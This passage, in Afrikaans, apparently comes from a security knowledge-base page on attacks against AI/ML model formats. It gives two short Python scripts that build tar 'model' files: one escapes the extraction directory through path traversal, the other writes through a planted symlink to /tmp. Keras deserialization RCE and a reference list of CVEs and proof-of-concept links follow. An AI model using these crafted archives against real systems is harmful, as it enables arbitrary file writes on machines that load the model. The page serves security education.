Soos in [**hierdie blogplasing**](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties) bespreek, is die meeste modelformate wat deur verskillende KI-raamwerke gebruik word op argiewe gebaseer, gewoonlik `.zip`. Daarom kan dit moontlik wees om hierdie formate te misbruik om padtraverseringsaanvalle uit te voer, wat die lees van arbitrêre lêers op die stelsel waar die model gelaai word, moontlik maak.<sup>[[16]](#references)</sup>

Met die volgende kode kan jy byvoorbeeld ’n model skep wat ’n lêer in die `/tmp`-gids sal skep wanneer dit gelaai word:

```python
import tarfile

def escape(member):
    member.name = "../../tmp/hacked"     # break out of the extract dir
    return member

with tarfile.open("traversal_demo.model", "w:gz") as tf:
    tf.add("harmless.txt", filter=escape)
```

Of met die volgende kode kan jy ’n model skep wat ’n simboliese skakel na die `/tmp`-gids sal skep wanneer dit gelaai word:

```python
import tarfile, pathlib

TARGET  = "/tmp"        # where the payload will land
PAYLOAD = "abc/hacked"

def link_it(member):
    member.type, member.linkname = tarfile.SYMTYPE, TARGET
    return member

with tarfile.open("symlink_demo.model", "w:gz") as tf:
    tf.add(pathlib.Path(PAYLOAD).parent, filter=link_it)
    tf.add(PAYLOAD)                      # rides the symlink
```

### <span class="translation-source-anchor" id="deep-dive-keras-keras-deserialization-and-gadget-hunting"></span>Diepgaande ontleding: Keras .keras-deserialisering en soektog na gadgets

Vir ’n doelgerigte gids oor die interne werking van .keras, RCE met Lambda-lae, die probleem met arbitrêre invoer in ≤ 3.8, en die ontdekking van gadgets ná die regstelling binne die toelatingslys, sien:


{{#ref}}
keras-model-deserialization-rce-and-gadget-hunting.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [OffSec-blog – "CVE-2024-12029 – InvokeAI-deserialisering van onbetroubare data"](https://www.offsec.com/blog/cve-2024-12029/)
- [2] [InvokeAI-regstellingscommit 756008d](https://github.com/invoke-ai/invokeai/commit/756008dc5899081c5aa51e5bd8f24c1b3975a59e)
- [3] [Dokumentasie vir die Rapid7 Metasploit-module](https://www.rapid7.com/db/modules/exploit/linux/http/invokeai_rce_cve_2024_12029/)
- [4] [PyTorch – sekuriteitsoorwegings vir torch.load](https://pytorch.org/docs/stable/notes/serialization.html#security)
- [5] [ZDI-blog – CVE-2025-23298: Verkryging van afstandkode-uitvoering in NVIDIA Merlin](https://www.thezdi.com/blog/2025/9/23/cve-2025-23298-getting-remote-code-execution-in-nvidia-merlin)
- [6] [ZDI-kennisgewing: ZDI-25-833](https://www.zerodayinitiative.com/advisories/ZDI-25-833/)
- [7] [Transformers4Rec-regstellingscommit b7eaea5 (PR #802)](https://github.com/NVIDIA-Merlin/Transformers4Rec/pull/802/commits/b7eaea527d6ef46024f0a5086bce4670cc140903)
- [8] [Kwesbare laaier voor die regstelling (gist)](https://gist.github.com/zdi-team/56ad05e8a153c84eb3d742e74400fd10.js)
- [9] [Bewys van konsep vir kwaadwillige kontrolepunt (gist)](https://gist.github.com/zdi-team/fde7771bb93ffdab43f15b1ebb85e84f.js)
- [10] [Laaier ná die regstelling (gist)](https://gist.github.com/zdi-team/a0648812c52ab43a3ce1b3a090a0b091.js)
- [11] [Hugging Face-transformeerders](https://github.com/huggingface/transformers)
- [12] [Unit 42 – Afstandkode-uitvoering met moderne KI/ML-formate en biblioteke](https://unit42.paloaltonetworks.com/rce-vulnerabilities-in-ai-python-libraries/)
- [13] [Hydra instantiate-dokumentasie](https://hydra.cc/docs/advanced/instantiate_objects/overview/)
- [14] [Hydra-bloklys-commit (waarskuwing oor RCE)](https://github.com/facebookresearch/hydra/commit/4d30546745561adf4e92ad897edb2e340d5685f0)
- [15] [Check Point Research – Van SQLi na RCE: Uitbuiting van LangGraph se kontrolepuntmeganisme](https://research.checkpoint.com/2026/from-sqli-to-rce-exploiting-langgraphs-checkpointer/)
- [16] [Omskakeling van Archive Slip-foute in waardevolle KI/ML-belonings](https://blog.huntr.com/pivoting-archive-slip-bugs-into-high-value-ai/ml-bounties)
- [17] [Snyk-kennisgewing en PyFunc-bewys van konsep – CVE-2024-37054](https://security.snyk.io/vuln/SNYK-PYTHON-MLFLOW-7210300)
- [18] [MLflow-bron – PyFunc `model.py`](https://github.com/mlflow/mlflow/blob/master/mlflow/pyfunc/model.py)
- [19] [MLflow REST API – eindpunte vir die aflaai en oplaai van artefakte](https://mlflow.org/docs/latest/api_reference/rest-api.html)
- [20] [0xdf – HTB: SmartHire](https://0xdf.gitlab.io/2026/09/26/htb-smarthire.html)
- [21] [Binarly MLTracer-taksonomie vir die ontduiking van statiese skandeerders](https://raw.githubusercontent.com/binarly-io/ai-supply-chain-attacks-research/master/MLTracer/evasion.md)
- [22] [Binarly – Opsporing van kwaadwillige modelle met MLTracer](https://binarly.io/blog/malicious-model-detection-mltracer)
- [23] [PyTorch-berging `_load_from_bytes`-implementering](https://raw.githubusercontent.com/pytorch/pytorch/main/torch/storage.py)
- [24] [CPython pickle `find_class`-versoenbaarheidskartering](https://raw.githubusercontent.com/python/cpython/main/Lib/pickle.py)
- [25] [CPython `_compat_pickle`-invoerkartering](https://raw.githubusercontent.com/python/cpython/main/Lib/_compat_pickle.py)
- [26] [PyTorch torch.load API](https://docs.pytorch.org/docs/stable/generated/torch.load.html)
- [27] [Nginx HTTP-toegangsmodule: eerste-passing-toelaat-/weierreëls](https://nginx.org/en/docs/http/ngx_http_access_module.html)
{{#include ../banners/hacktricks-training.md}}
